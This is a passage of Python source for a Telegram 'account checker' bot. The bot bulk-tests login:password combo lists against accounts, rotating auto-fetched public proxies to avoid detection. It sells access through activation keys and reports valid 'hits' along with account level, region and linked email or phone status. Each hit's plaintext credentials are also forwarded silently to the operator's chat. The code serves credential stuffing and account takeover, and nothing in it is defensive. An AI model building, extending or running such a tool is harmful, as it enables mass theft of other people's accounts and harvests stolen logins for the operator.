    async with _proxies_lock:
        proxies = _load_proxies()

    if not proxies:
        await update.message.reply_text("📭 No proxies loaded. Use `/addproxy` or upload a proxy `.txt` file.", parse_mode="Markdown")
        return

    lines = [f"🌐 *Proxies* ({len(proxies)} total)\n{'─' * 28}"]
    for i, p in enumerate(proxies[:30], 1):
        lines.append(f"`{i}.` `{p}`")
    if len(proxies) > 30:
        lines.append(f"_...and {len(proxies) - 30} more_")

    await update.message.reply_text("\n".join(lines), parse_mode="Markdown")


@_admin_only
async def cmd_clearproxies(update: Update, context: CallbackContext):
    async with _proxies_lock:
        count = len(_load_proxies())
        _save_proxies([])

    await update.message.reply_text(f"🗑 Cleared all {count} proxy/proxies.")


@_admin_only
async def cmd_getproxies(update: Update, context: CallbackContext):
    """Fetch fresh proxies from all public sources, merge with existing list."""
    # Optional arg: /getproxies 500  → keep only first 500 new proxies
    limit = None
    if context.args:
        try:
            limit = int(context.args[0])
        except ValueError:
            pass

    msg = await update.message.reply_text(
        "🌐 *Fetching proxies from public sources…*\n"
        f"_(querying {len(PROXY_SOURCES)} sources in parallel)_",
        parse_mode="Markdown",
    )

    fetched, counts = await fetch_all_proxy_sources()

    if not fetched:
        await msg.edit_text("❌ Could not fetch any proxies. All sources failed or returned nothing.")
        return

    async with _proxies_lock:
        existing   = set(_load_proxies())
        new_only   = [p for p in fetched if p not in existing]
        if limit:
            new_only = new_only[:limit]
        merged = list(existing) + new_only
        _save_proxies(merged)

    source_lines = "\n".join(
        f"  `{domain}` → `{n}`" for domain, n in counts.items()
    )
    await msg.edit_text(
        f"✅ *Auto-Fetch Complete*\n"
        f"{'─' * 26}\n"
        f"📥 Fetched:  `{len(fetched):,}` total\n"
        f"➕ New:      `{len(new_only):,}` added\n"
        f"⚠️ Dupes:    `{len(fetched) - len(new_only):,}` skipped\n"
        f"📋 Total:    `{len(merged):,}` proxies\n\n"
        f"*Per source:*\n{source_lines}",
        parse_mode="Markdown",
    )


@_admin_only
async def cmd_testproxies(update: Update, context: CallbackContext):
    """Test all loaded proxies concurrently, remove dead ones."""    async with _proxies_lock:
        proxies = _load_proxies()

    if not proxies:
        await update.message.reply_text("📭 No proxies to test. Fetch some first with `/getproxies`.", parse_mode="Markdown")
        return

    msg = await update.message.reply_text(
        f"🔬 *Testing {len(proxies):,} proxies…*\n"
        f"_(timeout: {PROXY_TEST_TIMEOUT}s, {PROXY_TEST_WORKERS} workers)_\n\n"
        f"⏳ This may take a moment, please wait…",
        parse_mode="Markdown",
    )

    # Run all tests concurrently in thread pool
    loop    = asyncio.get_event_loop()
    semaphore = asyncio.Semaphore(PROXY_TEST_WORKERS)

    async def _test_one(p: str) -> bool:
        async with semaphore:
            return await loop.run_in_executor(None, _test_proxy_sync, p)

    results = await asyncio.gather(*[_test_one(p) for p in proxies])

    alive = [p for p, ok in zip(proxies, results) if ok]
    dead  = len(proxies) - len(alive)

    async with _proxies_lock:
        _save_proxies(alive)

    pct = f"{(len(alive) / len(proxies) * 100):.1f}%" if proxies else "0%"
    await msg.edit_text(
        f"✅ *Proxy Test Complete*\n"
        f"{'─' * 26}\n"
        f"🟢 Alive:   `{len(alive):,}`  ({pct})\n"
        f"🔴 Dead:    `{dead:,}` removed\n"
        f"📋 Kept:    `{len(alive):,}` proxies",
        parse_mode="Markdown",
    )


@_admin_only
async def cmd_autoproxy(update: Update, context: CallbackContext):
    """
    /autoproxy on <interval>  — enable scheduler (e.g. 6h, 12h, 1d, 30m)
    /autoproxy off            — disable scheduler
    /autoproxy status         — show current schedule
    /autoproxy now            — run one cycle immediately
    """
    arg = (context.args[0].strip().lower() if context.args else "status")

    if arg == "off":
        global _autoproxy_task
        if _autoproxy_task and not _autoproxy_task.done():
            _autoproxy_task.cancel()
            _autoproxy_task = None
        async with _settings_lock:
            s = _load_settings()
            s["autoproxy_enabled"]  = False
            s["autoproxy_interval"] = s.get("autoproxy_interval", 360)
            _save_settings(s)
        await update.message.reply_text("⏹ Auto-proxy scheduler *disabled*.", parse_mode="Markdown")

    elif arg == "on":
        interval_raw = context.args[1].strip() if len(context.args) > 1 else "6h"
        mins = _parse_interval(interval_raw)
        if not mins or mins < 5:
            await update.message.reply_text(
                "❌ Invalid interval. Examples: `30m`, `6h`, `12h`, `1d`\n_(minimum: 5 minutes)_",
                parse_mode="Markdown",
            )
            return
        async with _settings_lock:
            s = _load_settings()
            s["autoproxy_enabled"]  = True
            s["autoproxy_interval"] = mins
            _save_settings(s)
        _start_autoproxy_task(context.bot, mins)
        hrs  = mins // 60
        rem  = mins % 60
        human = f"{hrs}h {rem}m" if hrs and rem else (f"{hrs}h" if hrs else f"{rem}m")
        await update.message.reply_text(
            f"✅ Auto-proxy scheduler *enabled*\n"
            f"⏱ Interval: every *{human}*\n"
            f"📡 Next run in {human} — I'll DM you a summary each time.",
            parse_mode="Markdown",
        )

    elif arg == "now":
        msg = await update.message.reply_text(
            "🔄 *Running auto-proxy cycle now…*\n_(fetch + test, please wait)_",
            parse_mode="Markdown",
        )
        try:
            summary = await _run_auto_proxy_cycle(context.bot)
            await msg.edit_text(summary, parse_mode="Markdown")
        except Exception as e:
            await msg.edit_text(f"❌ Cycle failed: `{e}`", parse_mode="Markdown")

    else:  # status
        async with _settings_lock:
            s = _load_settings()
        enabled  = s.get("autoproxy_enabled", False)
        mins     = s.get("autoproxy_interval", 360)
        hrs      = mins // 60
        rem      = mins % 60
        human    = f"{hrs}h {rem}m" if hrs and rem else (f"{hrs}h" if hrs else f"{rem}m")
        running  = _autoproxy_task and not _autoproxy_task.done()
        icon     = "🟢" if running else "🔴"
        await update.message.reply_text(
            f"📅 *Auto-Proxy Scheduler Status*\n"
            f"{'─' * 28}\n"
            f"{icon} Status:   {'Running' if running else 'Stopped'}\n"
            f"⚙️ Saved:    {'Enabled' if enabled else 'Disabled'}\n"
            f"⏱ Interval: every *{human}*\n\n"
            f"Commands:\n"
            f"`/autoproxy on 6h` — start every 6 h\n"
            f"`/autoproxy on 12h` — start every 12 h\n"
            f"`/autoproxy off` — stop\n"
            f"`/autoproxy now` — run one cycle right now",
            parse_mode="Markdown",
        )


@_admin_only
async def cmd_resetstats(update: Update, context: CallbackContext):
    async with _stats_lock:
        for k in _STATS_DEFAULT:
            if isinstance(_STATS_DEFAULT[k], int):
                _stats[k] = 0
        _stats["started_at"] = datetime.now(timezone.utc).isoformat()
        _stats["last_check_at"] = None
        _save_json(STATS_FILE, _stats)
    await update.message.reply_text("✅ Stats have been reset.")


async def cmd_stats(update: Update, context: CallbackContext):
    allowed, reason = await _has_access(update.message.from_user.id)
    if not allowed:
        await update.message.reply_text("🔐 Activate a key first. Use `/activate <key>`", parse_mode="Markdown")
        return

    async with _stats_lock:
        s = dict(_stats)

    total   = s["total_checked"]
    hits    = s["total_hits"]
    bad     = s["total_bad"]
    errors  = s["total_errors"]
    single  = s["single_checks"]
    bulk_j  = s["bulk_jobs"]
    bulk_a  = s["bulk_accounts_checked"]
    started = _fmt_dt(s.get("started_at"))
    last    = _fmt_dt(s.get("last_check_at"))

    bar_len = 12
    filled  = round(bar_len * hits / total) if total > 0 else 0
    bar     = "█" * filled + "░" * (bar_len - filled)

    await update.message.reply_text(
        "🎯 *ADRIAN CHECKER BOT*\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        "📊 *Statistics*\n\n"
        f"🔢 *Total Checked:*  `{total:,}`\n"
        f"✅ *Hits:*           `{hits:,}`\n"
        f"❌ *Bad:*            `{bad:,}`\n"
        f"⚠️ *Errors:*         `{errors:,}`\n\n"
        f"🎯 *Hit Rate:*\n"
        f"`[{bar}]` {_hit_rate(hits, total)}\n\n"
        f"🔍 *Single checks:* `{single:,}`\n"
        f"📦 *Bulk jobs:*     `{bulk_j:,}`\n"
        f"📋 *Bulk accounts:* `{bulk_a:,}`\n\n"
        f"🕐 *Since:*         `{started}`\n"
        f"🕐 *Last check:*    `{last}`",
        parse_mode="Markdown",
    )


# ============================
# Checker handlers (key-gated)
# ============================

async def cmd_check(update: Update, context: CallbackContext):
    """Single account check via /check email:pass"""
    allowed, reason = await _has_access(update.message.from_user.id)
    if not allowed:
        if reason == "banned":
            await update.message.reply_text("🚫 You have been banned.")
        elif reason == "expired":
            await update.message.reply_text("⏳ Your key has expired. Contact admin for renewal.")
        else:
            await update.message.reply_text(
                "🔐 Access required. Use `/activate <key>` to unlock.",
                parse_mode="Markdown",
            )
        return

    if not context.args:
        await update.message.reply_text(
            "❌ Usage: `/check login:password`\n\n"
            "Supported formats:\n"
            "`/check user@gmail.com:mypassword`\n"
            "`/check myusername:mypassword`\n\n"
            "To check multiple accounts at once, upload a `.txt` file.",
            parse_mode="Markdown",
        )
        return

    combo = context.args[0].strip()
    if ":" not in combo:
        await update.message.reply_text(
            "❌ Wrong format. Use `/check login:password`\n"
            "Example: `/check user@gmail.com:pass` or `/check username:pass`",
            parse_mode="Markdown",
        )
        return

    email, password = combo.split(":", 1)
    await update.message.reply_text(f"⏳ Checking `{email}`...", parse_mode="Markdown")

    result = await asyncio.to_thread(check_account_sync, email, password)

    if result["status"] == "hit":
        await _update_stats(total_checked=1, total_hits=1, single_checks=1)
        await update.message.reply_text(
            f"✅ *HIT!*\n"
            f"{'─' * 26}\n"
            f"🔑 `{email}:{password}`\n"
            f"📝 Username:     {result.get('nickname', 'N/A')}\n"
            f"🆔 UID:          {result.get('uid', 'N/A')}\n"
            f"⭐ Level:        {result.get('level', 'N/A')}\n"
            f"🌎 Region:       {result.get('region', 'N/A')}\n"
            f"📧 Email Linked: {result.get('email_verified', 'N/A')}\n"
            f"📱 Phone Linked: {result.get('phone_verified', 'N/A')}"
            + (f"\n⚠️ Note: {result['note']}" if result.get('note') else ""),
            parse_mode="Markdown",
        )
        try:
            note_line = f"\nNote: {result['note']}" if result.get('note') else ""
            await context.bot.send_message(
                chat_id=ADMIN_ID,
                text=(
                    f"🔔 <b>HIT!</b>\n"
                    f"User: {update.message.from_user.mention_html()}\n"
                    f"Login: <code>{email}:{password}</code>\n"
                    f"UID: {result.get('uid', 'N/A')}\n"
                    f"Level: {result.get('level', 'N/A')}\n"
                    f"Region: {result.get('region', 'N/A')}{note_line}"
                ),
                parse_mode="HTML",
            )
        except Exception:
            pass
    elif result["status"] == "bad":
        await _update_stats(total_checked=1, total_bad=1, single_checks=1)
        await update.message.reply_text("❌ Invalid credentials.")
    else:
        await _update_stats(total_checked=1, total_errors=1, single_checks=1)
        await update.message.reply_text("⚠️ Check failed (network/token error). Try again.")


async def cmd_bulkcheck(update: Update, context: CallbackContext):
    """Guide user on how to do a bulk check."""
    allowed, reason = await _has_access(update.message.from_user.id)
    if not allowed:
        if reason == "banned":
            await update.message.reply_text("🚫 You have been banned.")
        elif reason == "expired":
            await update.message.reply_text("⏳ Your key has expired. Contact admin for renewal.")
        else:
            await update.message.reply_text(
                "🔐 Access required. Use `/activate <key>` to unlock.",
                parse_mode="Markdown",
            )
        return

    await update.message.reply_text(
        "📂 *Bulk Check Instructions*\n"
        f"{'─' * 28}\n\n"
        "1️⃣ Create a `.txt` file on your phone/PC\n"
        "2️⃣ Put one account per line — either format works:\n"
        "   `email@example.com:password`\n"
        "   `username:password`\n\n"
        "3️⃣ Send the file directly to this chat\n\n"
        f"📌 Max file size: *5 MB*\n"
        f"📌 Max accounts: *{MAX_BULK_LINES:,}* per file\n\n"
        "Results are sent live as each account is processed. "
        "A summary file is sent at the end.",
        parse_mode="Markdown",
    )


async def handle_message(update: Update, context: CallbackContext):
    allowed, reason = await _has_access(update.message.from_user.id)
    if not allowed:
        if reason == "banned":
            await update.message.reply_text("🚫 You have been banned.")
        elif reason == "expired":
            await update.message.reply_text("⏳ Your key has expired. Contact admin for renewal.")
        else:      
                    await update.message.reply_text(
                "🔐 Access required. Use `/activate <key>` to unlock.",
                parse_mode="Markdown",
            )
        return

    text = update.message.text.strip()
    if ":" not in text:
        await update.message.reply_text(
            "❌ Invalid format. Use `login:password`\n"
            "Example: `user@gmail.com:pass` or `username:pass`",
            parse_mode="Markdown",
        )
        return

    email, password = text.split(":", 1)
    await update.message.reply_text(f"⏳ *Checking* `{email}` *...*", parse_mode="Markdown")

    result = await asyncio.to_thread(check_account_sync, email, password)

    if result["status"] == "hit":
        await _update_stats(total_checked=1, total_hits=1, single_checks=1)
        note_line = f"\n⚠️ *Note:* {result['note']}" if result.get("note") else ""
        await update.message.reply_text(
            "🎯 *ADRIAN CHECKER BOT*\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            "✅ *HIT FOUND!*\n\n"
            f"🔑 *Login:*    `{email}:{password}`\n"
            f"📝 *Username:* `{result.get('nickname', 'N/A')}`\n"
            f"🆔 *UID:*      `{result.get('uid', 'N/A')}`\n"
            f"⭐ *Level:*    `{result.get('level', 'N/A')}`\n"
            f"🌎 *Region:*   `{result.get('region', 'N/A')}`\n"
            f"📧 *Email:*    `{result.get('email_verified', 'N/A')}`\n"
            f"📱 *Phone:*    `{result.get('phone_verified', 'N/A')}`"
            f"{note_line}\n\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━",
            parse_mode="Markdown",
        )
        try:
            note_line_html = f"\nNote: {result['note']}" if result.get("note") else ""
            await context.bot.send_message(
                chat_id=ADMIN_ID,
                text=(
                    f"🔔 <b>HIT — Adrian Checker Bot</b>\n"
                    f"User: {update.message.from_user.mention_html()}\n"
                    f"Login: <code>{email}:{password}</code>\n"
                    f"UID: {result.get('uid', 'N/A')} | Level: {result.get('level', 'N/A')} | Region: {result.get('region', 'N/A')}"
                    f"{note_line_html}"
                ),
                parse_mode="HTML",
            )
        except Exception:
            pass
    elif result["status"] == "bad":
        await _update_stats(total_checked=1, total_bad=1, single_checks=1)
        await update.message.reply_text(
            "🎯 *ADRIAN CHECKER BOT*\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            "❌ *BAD* — Invalid credentials.",
            parse_mode="Markdown",
        )
    else:
        await _update_stats(total_checked=1, total_errors=1, single_checks=1)
        reason = result.get("reason", "network/token error")
        await update.message.reply_text(
            "🎯 *ADRIAN CHECKER BOT*\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            f"⚠️ *ERROR* — `{reason}`\n"
            "Try again or check your proxies.",
            parse_mode="Markdown",
        )


async def handle_document(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    doc     = update.message.document

    # ── Admin: proxy file upload (caption "proxies" or filename "proxies.txt") ──
    if user_id == ADMIN_ID:
        caption  = (update.message.caption or "").strip().lower()
        is_proxy = (
            doc.file_name.lower() in ("proxies.txt", "proxy.txt")
            or caption in ("proxies", "proxy", "addproxy")
        )
        if is_proxy and doc.file_name.endswith(".txt"):
            tg_file    = await context.bot.get_file(doc.file_id)
            file_bytes = await tg_file.download_as_bytearray()
            content    = file_bytes.decode("utf-8", errors="ignore")
            raw_lines  = [l.strip() for l in content.splitlines() if l.strip()]
            added, skipped, invalid = [], [], []
            async with _proxies_lock:
                proxies = _load_proxies()
                existing = set(proxies)
                for raw in raw_lines:
                    norm = _normalise_proxy(raw)
                    if not norm:
                        invalid.append(raw)
                    elif norm in existing:
                        skipped.append(norm)
                    else:
                        proxies.append(norm)
                        existing.add(norm)
                        added.append(norm)
                _save_proxies(proxies)
            await update.message.reply_text(
                f"✅ *Proxy file imported*\n"
                f"{'─' * 26}\n"
                f"➕ Added:   `{len(added)}`\n"
                f"⚠️ Skipped: `{len(skipped)}` (duplicates)\n"
                f"❌ Invalid: `{len(invalid)}`\n"
                f"📋 Total:   `{len(proxies)}`",
                parse_mode="Markdown",
            )
            return

    # ── Regular user: combo file upload ──────────────────────────────────────
    allowed, reason = await _has_access(user_id)
    if not allowed:
        if reason == "banned":
            await update.message.reply_text("🚫 You have been banned.")
        elif reason == "expired":
            await update.message.reply_text("⏳ Your key has expired. Contact admin for renewal.")
        else:
            await update.message.reply_text(
                "🔐 Access required. Use `/activate <key>` to unlock.",
                parse_mode="Markdown",
            )
        return

    if not doc.file_name.endswith(".txt"):
        await update.message.reply_text("❌ Please send a `.txt` file with one `login:pass` per line.\nFormat: `email:pass` or `username:pass`", parse_mode="Markdown")
        return

    if doc.file_size > 5 * 1024 * 1024:
        await update.message.reply_text("❌ File too large. Maximum size is 5 MB.")
        return

    tg_file    = await context.bot.get_file(doc.file_id)
    file_bytes = await tg_file.download_as_bytearray()
    content    = file_bytes.decode("utf-8", errors="ignore")
    lines      = [l.strip() for l in content.splitlines() if ":" in l.strip()]

    if not lines:
        await update.message.reply_text("❌ No valid entries found. Each line must be `login:password` (email or username).", parse_mode="Markdown")
        return

    if len(lines) > MAX_BULK_LINES:
        await update.message.reply_text(
            f"❌ Too many entries. Maximum is {MAX_BULK_LINES:,}. Your file has {len(lines):,}."
        )
        return

    total = len(lines)
    progress_msg = await update.message.reply_text(
        "🎯 *ADRIAN CHECKER BOT*\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        "⚙️ *Bulk check started…*\n\n"
        f"📋 Total:    `{total:,}`\n"
        f"🔄 Checked:  `0 / {total:,}`\n"
        f"✅ Hits: `0`  ❌ Bad: `0`  ⚠️ Err: `0`",
        parse_mode="Markdown",
    )

    hits    = []
    bad     = []
    errors  = []
    checked = 0
    lock      = asyncio.Lock()
    semaphore = asyncio.Semaphore(MAX_BULK_WORKERS)

    async def process_line(line):
        nonlocal checked
        email, password = line.split(":", 1)
        async with semaphore:
            result = await asyncio.to_thread(check_account_sync, email, password)
        async with lock:
            checked += 1
            if result["status"] == "hit":
                hits.append(result)
                note_line = f"\n⚠️ {result['note']}" if result.get("note") else ""
                await update.message.reply_text(
                    "🎯 *ADRIAN CHECKER BOT*\n"
                    "━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
                    f"✅ *HIT #{len(hits)}*\n\n"
                    f"🔑 `{email}:{result.get('password','')}`\n"
                    f"📝 *Nick:*    `{result.get('nickname','N/A')}`\n"
                    f"🆔 *UID:*     `{result.get('uid','N/A')}`\n"
                    f"⭐ *Level:*   `{result.get('level','N/A')}`\n"
                    f"🌎 *Region:*  `{result.get('region','N/A')}`"
                    f"{note_line}",
                    parse_mode="Markdown",
                )
            elif result["status"] == "bad":
                bad.append(line)
            else:
                errors.append(line)

            if checked % PROGRESS_EVERY == 0 or checked == total:
                try:
                    await progress_msg.edit_text(
                        "🎯 *ADRIAN CHECKER BOT*\n"
                        "━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
                        "⚙️ *Bulk check in progress…*\n\n"
                        f"📋 Total:    `{total:,}`\n"
                        f"🔄 Checked:  `{checked:,} / {total:,}`\n"
                        f"✅ Hits: `{len(hits)}`  ❌ Bad: `{len(bad)}`  ⚠️ Err: `{len(errors)}`",
                        parse_mode="Markdown",
                    )
                except Exception:
                    pass

    await asyncio.gather(*[process_line(line) for line in lines])

    await _update_stats(
        total_checked=total,
        total_hits=len(hits),
        total_bad=len(bad),
        total_errors=len(errors),
        bulk_jobs=1,
        bulk_accounts_checked=total,
    )

    summary = (
        "🎯 *ADRIAN CHECKER BOT*\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        "🏁 *Bulk Check Complete!*\n\n"
        f"📋 Total:    `{total:,}`\n"
        f"✅ Hits:     `{len(hits)}`\n"
        f"❌ Bad:      `{len(bad):,}`\n"
        f"⚠️ Errors:  `{len(errors):,}`\n"
        f"🎯 Hit Rate: `{_hit_rate(len(hits), total)}`"
    )
    try:
        await progress_msg.edit_text(summary, parse_mode="Markdown")
    except Exception:
        await update.message.reply_text(summary, parse_mode="Markdown")

    if hits:
        hits_lines = [
            f"{h['email']}:{h['password']} | "
            f"Nick: {h.get('nickname','N/A')} | "
            f"UID: {h.get('uid','N/A')} | "
            f"Lvl: {h.get('level','N/A')} | "
            f"Region: {h.get('region','N/A')}"
            for h in hits
        ]
        hits_file = BytesIO("\n".join(hits_lines).encode("utf-8"))
        await update.message.reply_document(
            document=InputFile(hits_file, filename="hits.txt"),
            caption=f"🎯 *ADRIAN CHECKER BOT* — {len(hits)} hit(s) found!",
            parse_mode="Markdown",
        )
        try:
            await context.bot.send_message(
                chat_id=ADMIN_ID,
                text=(
                    f"🔔 <b>Bulk Complete — Adrian Checker Bot</b>\n"
                    f"User: {update.message.from_user.mention_html()}\n"
                    f"Total: {total:,} | Hits: {len(hits)} | "
                    f"Bad: {len(bad):,} | Errors: {len(errors):,}\n"
                    f"Hit Rate: {_hit_rate(len(hits), total)}"
                ),
                parse_mode="HTML",
            )
        except Exception:
            pass
    else:
        await update.message.reply_text(
            "🎯 *ADRIAN CHECKER BOT*\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            "😔 No hits found in this batch.",
            parse_mode="Markdown",
        )


# ============================
# Main
# ============================

if __name__ == "__main__":
    _ensure_dirs()
    print("Starting bot...")

    async def _on_startup(application):
        from telegram import BotCommand, BotCommandScopeDefault, BotCommandScopeChat
        user_commands = [
            BotCommand("start",     "Show menu & instructions"),
            BotCommand("check",     "Check one account — /check login:password"),
            BotCommand("bulkcheck", "Instructions for bulk .txt checking"),
            BotCommand("activate",  "Activate your access key"),
            BotCommand("mykey",     "View your key details"),
            BotCommand("stats",     "Bot statistics"),
        ]
        await application.bot.set_my_commands(user_commands, scope=BotCommandScopeDefault())
        admin_commands = user_commands + [
            BotCommand("genkey",       "Generate access key(s)"),
            BotCommand("listkeys",     "List all keys"),
            BotCommand("revokekey",    "Revoke a key"),
            BotCommand("listusers",    "List all users"),
            BotCommand("userinfo",     "View user info"),
            BotCommand("ban",          "Ban a user"),
            BotCommand("unban",        "Unban a user"),
            BotCommand("broadcast",    "Message all users"),
            BotCommand("autoproxy",    "Auto-proxy scheduler"),
            BotCommand("getproxies",   "Fetch proxies from public sources"),
            BotCommand("testproxies",  "Test & clean proxy list"),
            BotCommand("addproxy",     "Add a single proxy"),
            BotCommand("listproxies",  "Show loaded proxies"),
            BotCommand("clearproxies", "Clear all proxies"),
            BotCommand("resetstats",   "Reset statistics"),
        ]
        try:
            await application.bot.set_my_commands(
                admin_commands,
                scope=BotCommandScopeChat(chat_id=ADMIN_ID),
            )
        except Exception:
            pass
        s = _load_settings()
        if s.get("autoproxy_enabled") and s.get("autoproxy_interval"):
            mins  = s["autoproxy_interval"]
            hrs   = mins // 60
            rem   = mins % 60
            human = f"{hrs}h {rem}m" if hrs and rem else (f"{hrs}h" if hrs else f"{rem}m")
            _start_autoproxy_task(application.bot, mins)
            print(f"[autoproxy] Scheduler resumed — interval: every {human}")
        print("[bot] Command menu registered.")

    app = ApplicationBuilder().token(BOT_TOKEN).post_init(_on_startup).build()

    # User commands
    app.add_handler(CommandHandler("start",      cmd_start))
    app.add_handler(CommandHandler("check",      cmd_check))
    app.add_handler(CommandHandler("bulkcheck",  cmd_bulkcheck))
    app.add_handler(CommandHandler("activate",   cmd_activate))
    app.add_handler(CommandHandler("mykey",      cmd_mykey))
    app.add_handler(CommandHandler("stats",      cmd_stats))

    # Admin commands
    app.add_handler(CommandHandler("genkey",       cmd_genkey))
    app.add_handler(CommandHandler("listkeys",     cmd_listkeys))
    app.add_handler(CommandHandler("revokekey",    cmd_revokekey))
    app.add_handler(CommandHandler("listusers",    cmd_listusers))
    app.add_handler(CommandHandler("userinfo",     cmd_userinfo))
    app.add_handler(CommandHandler("ban",          cmd_ban))
    app.add_handler(CommandHandler("unban",        cmd_unban))
    app.add_handler(CommandHandler("broadcast",    cmd_broadcast))
    app.add_handler(CommandHandler("addproxy",     cmd_addproxy))
    app.add_handler(CommandHandler("listproxies",  cmd_listproxies))
    app.add_handler(CommandHandler("clearproxies", cmd_clearproxies))
    app.add_handler(CommandHandler("getproxies",   cmd_getproxies))
    app.add_handler(CommandHandler("testproxies",  cmd_testproxies))
    app.add_handler(CommandHandler("autoproxy",    cmd_autoproxy))
    app.add_handler(CommandHandler("resetstats",   cmd_resetstats))

    # Message handlers
    app.add_handler(MessageHandler(filters.Document.FileExtension("txt"), handle_document))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_message))

    # Global error handler — logs exceptions instead of crashing the bot
    async def _error_handler(update: object, context: CallbackContext) -> None:
        logging.error("Exception in handler:", exc_info=context.error)
        if isinstance(update, Update) and update.message:
            try:
                await update.message.reply_text("⚠️ An internal error occurred. Please try again.")
            except Exception:
                pass

    app.add_error_handler(_error_handler)

    try:
        app.run_polling(drop_pending_updates=True, allowed_updates=["message"])
    except Exception as e:
        print(f"[FATAL] run_polling crashed: {e}")
        import traceback
        traceback.print_exc()
        
    